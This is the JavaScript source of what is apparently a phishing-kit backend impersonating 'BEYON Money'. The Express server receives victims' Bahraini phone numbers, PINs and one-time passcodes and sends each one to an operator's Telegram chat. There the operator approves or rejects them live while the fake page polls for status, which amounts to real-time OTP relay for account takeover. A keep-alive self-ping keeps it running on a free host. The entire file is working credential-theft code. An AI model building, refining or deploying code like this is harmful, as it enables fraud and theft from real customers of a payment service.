const express = require('express');
const path = require('path');
const { Telegraf } = require('telegraf');
const https = require('https');
const cors = require('cors');
require('dotenv').config();

// ==========================================
// 1. DATABASE (In-Memory)
// ==========================================
const db = new Map();
function getRequest(id) {
  const req = db.get(id) || { status: 'none', step: 0 };
  console.log(`[POLL] Checking ID: ${id} -> Status: ${req.status}`);
  return req;
}
function updateStatus(id, status, step) {
  db.set(id, { status: status, step: step });
  console.log(`🚨 [DB UPDATE] ID: ${id} -> NEW Status: ${status}`);
}

// ==========================================
// 2. TELEGRAM SETUP
// ==========================================
const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const esc = (str) => String(str).replace(/[&<>"']/g, (m) => ({
  '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
}[m]));

const sendTelegramMessage = async (text, extra = {}) => {
  try {
    return await bot.telegram.sendMessage(process.env.TELEGRAM_CHAT_ID, text, { parse_mode: 'HTML', ...extra });
  } catch (error) {
    console.error('\n❌ TELEGRAM ERROR:', error.message);
    throw error;
  }
};

// ==========================================
// 3. EXPRESS SERVER
// ==========================================
const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ---------- Health check ----------
app.get('/health', (req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    ts: new Date().toISOString()
  });
});

// API: Submit Login
app.post('/api/login', async (req, res) => {
  const { requestId, phone, pin } = req.body;
  console.log(`\n[API] Received LOGIN for ID: ${requestId}`);
  updateStatus(requestId, 'pending_login', 1);

  const message = `
🔐 <b>BEYON Money Login</b>
🆔 ID: <code>${requestId}</code>
📱 Phone: +973 ${esc(phone)}
🔑 PIN: <code>${esc(pin)}</code>
  `;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: 'LOGIN_OK|' + requestId },
      { text: '❌ Reject', callback_data: 'LOGIN_FAIL|' + requestId }
    ]]
  };

  try {
    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error("Login Send Error:", err);
    res.status(500).json({ error: 'Failed' });
  }
});

// API: Submit OTP
app.post('/api/otp', async (req, res) => {
  const { requestId, otp } = req.body;
  console.log(`\n[API] Received OTP for ID: ${requestId}`);
  updateStatus(requestId, 'pending_otp', 2);

  const message = `
🔢 <b>BEYON Money OTP</b>
🆔 ID: <code>${requestId}</code>
OTP: <code>${esc(otp)}</code>
  `;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: 'OTP_OK|' + requestId },
      { text: '❌ Reject', callback_data: 'OTP_FAIL|' + requestId }
    ]]
  };

  try {
    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    console.error("OTP Send Error:", err);
    res.status(500).json({ error: 'Failed' });
  }
});

// API: Poll Status
app.get('/api/status/:requestId', (req, res) => {
  res.json(getRequest(req.params.requestId));
});

// ==========================================
// 4. BOT CALLBACK HANDLER
// ==========================================
bot.on('callback_query', async (ctx) => {
  const data = ctx.callbackQuery.data;
  if (!data || !data.includes('|')) return;

  const [action, requestId] = data.split('|');
  console.log(`\n🤖 [TELEGRAM CLICK] Action: ${action}, ID: ${requestId}`);

  try {
    let statusText = '';

    if (action === 'LOGIN_OK') {
      updateStatus(requestId, 'login_approved', 2);
      statusText = '✅ LOGIN APPROVED';
    }
    else if (action === 'LOGIN_FAIL') {
      updateStatus(requestId, 'login_rejected', 1);
      statusText = '❌ LOGIN REJECTED';
    }
    else if (action === 'OTP_OK') {
      updateStatus(requestId, 'success', 3);
      statusText = '✅ OTP VERIFIED';
    }
    else if (action === 'OTP_FAIL') {
      updateStatus(requestId, 'wrong_otp', 2);
      statusText = '❌ WRONG OTP';
    }

    await ctx.answerCbQuery('Updated!');

    try {
      await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
      await ctx.editMessageText(ctx.callbackQuery.message.text + '\n\n<b>Status: ' + statusText + '</b>', { parse_mode: 'HTML' });
    } catch (editError) {
      console.log("Could not edit message, but status was updated.");
    }

  } catch (error) {
    console.error('Error handling callback:', error);
  }
});

// ==========================================
// 5. STARTUP
// ==========================================
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`✅ Web server running on port ${PORT}`);
});

let retries = 0;
const maxRetries = 5;

function startBot() {
  console.log(`⏳ Connecting to Telegram...`);
  const agent = new https.Agent({ keepAlive: true });

  bot.launch({
    dropPendingUpdates: true,
    telegram: { agent: agent }
  }).then(() => {
    console.log('✅ Telegram Bot connected!');
  }).catch((err) => {
    console.error('❌ Connection failed:', err.message);
    retries++;
    if (retries < maxRetries) {
      setTimeout(startBot, 3000);
    }
  });
}

setTimeout(startBot, 1000);

// ==========================================
// 6. SELF-PING / KEEP-ALIVE
// ==========================================
// Uses RENDER_EXTERNAL_URL — Render injects this automatically on every service.
// Falls back to SELF_PING_URL if you've set it manually.
// Interval: 10 minutes (safely under Render's 15-minute idle limit)
// ==========================================
const SELF_URL = process.env.RENDER_EXTERNAL_URL || process.env.SELF_PING_URL;

if (SELF_URL) {
  setInterval(async () => {
    try {
      const res = await fetch(SELF_URL);
      console.log(`⏰ Self-ping to ${SELF_URL} → Status: ${res.status}`);
    } catch (e) {
      console.error(`⚠️ Self-ping failed: ${e.message}`);
    }
  }, 600000); // 10 minutes
  console.log(`🔄 Self-pinger activated for: ${SELF_URL}`);
} else {
  console.log(`ℹ️ SELF_URL not set. Self-pinger disabled (local mode).`);
}

process.once('SIGINT', () => { try { bot.stop('SIGINT'); } catch(e) {} process.exit(0); });
process.once('SIGTERM', () => { try { bot.stop('SIGTERM'); } catch(e) {} process.exit(0); });